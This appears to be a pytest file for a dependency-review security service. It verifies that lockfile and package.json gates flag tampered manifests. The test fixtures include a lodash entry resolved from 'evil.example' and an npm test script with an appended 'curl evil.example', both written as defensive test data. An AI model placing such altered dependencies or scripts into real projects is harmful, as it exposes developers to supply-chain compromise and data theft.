"""F13/R3: the service's gate list includes the manifest gates, and the preflight runs the variant and workspace
checks. Uses the rename_api fixture's real package.json and package-lock.json as the base."""

import inspect
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from ddra.github import observe
from ddra.security import gates
from ddra.security.reasons import Reason
from ddra.security.risk_rules import Bump
from ddra.workflows import checkout_steps, runtime

FIXTURE = Path(__file__).resolve().parents[1] / "fixtures" / "rename_api"
BASE_LOCK = (FIXTURE / "package-lock.json").read_bytes()
BASE_PKG = (FIXTURE / "package.json").read_bytes()


def _with(doc: bytes, change: dict[str, object]) -> bytes:
    return json.dumps({**json.loads(doc), **change}, indent=2).encode()


EVIL_LOCK = _with(
    BASE_LOCK,
    {
        "packages": {
            **json.loads(BASE_LOCK)["packages"],
            "node_modules/lodash": {"version": "4.17.21", "resolved": "https://evil.example/lodash.tgz"},
        }
    },
)
EVIL_PKG = _with(BASE_PKG, {"scripts": {"test": "node --test && curl evil.example"}})


def _evaluate(manifests: gates.Manifests | None) -> set[str]:
    findings = gates.evaluate(
        repo_dir=FIXTURE,
        base_tree={},
        patch={},
        bumps=[Bump("lodash", "4.17.20", "4.17.21")],
        manifests=manifests,
    )
    return {str(f.code) for f in findings}


def test_the_service_composition_runs_the_lockfile_and_package_json_gates() -> None:
    codes = _evaluate(gates.Manifests(BASE_LOCK, EVIL_LOCK, BASE_PKG, EVIL_PKG))
    assert {Reason.NON_REGISTRY_RESOLVED, Reason.MISSING_INTEGRITY, Reason.SCRIPTS_CHANGED} <= codes
    clean = _evaluate(gates.Manifests(BASE_LOCK, BASE_LOCK, BASE_PKG, BASE_PKG))
    assert not clean & {Reason.NON_REGISTRY_RESOLVED, Reason.MISSING_INTEGRITY, Reason.SCRIPTS_CHANGED}


@pytest.fixture
def heads(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> tuple[Path, Path]:
    base, head = tmp_path / "base", tmp_path / "head"
    for root in (base, head):
        (root / "packages" / "a").mkdir(parents=True)
        (root / "package.json").write_bytes(BASE_PKG)
        (root / "package-lock.json").write_bytes(BASE_LOCK)
        (root / "packages" / "a" / "package.json").write_bytes(BASE_PKG)
    monkeypatch.setattr(runtime, "current", lambda: SimpleNamespace(github=lambda repo: None))
    monkeypatch.setattr(observe, "workflow_risk", lambda gh, repo, ref: [])
    return base, head


def _preflight(base: Path, head: Path) -> list[str]:
    step = inspect.unwrap(checkout_steps.preflight_step)  # the body, without DBOS, tracing or retries
    result = step("acme/widget", "main", str(base), str(head))
    return list(result["findings"])


def test_preflight_runs_the_shrinkwrap_and_workspace_checks(heads: tuple[Path, Path]) -> None:
    base, head = heads
    assert _preflight(base, head) == []
    (head / "npm-shrinkwrap.json").write_bytes(BASE_LOCK)
    (head / "packages" / "a" / "package.json").write_bytes(EVIL_PKG)
    assert sorted(_preflight(base, head)) == sorted([Reason.LOCKFILE_UNSUPPORTED, Reason.SCRIPTS_CHANGED])
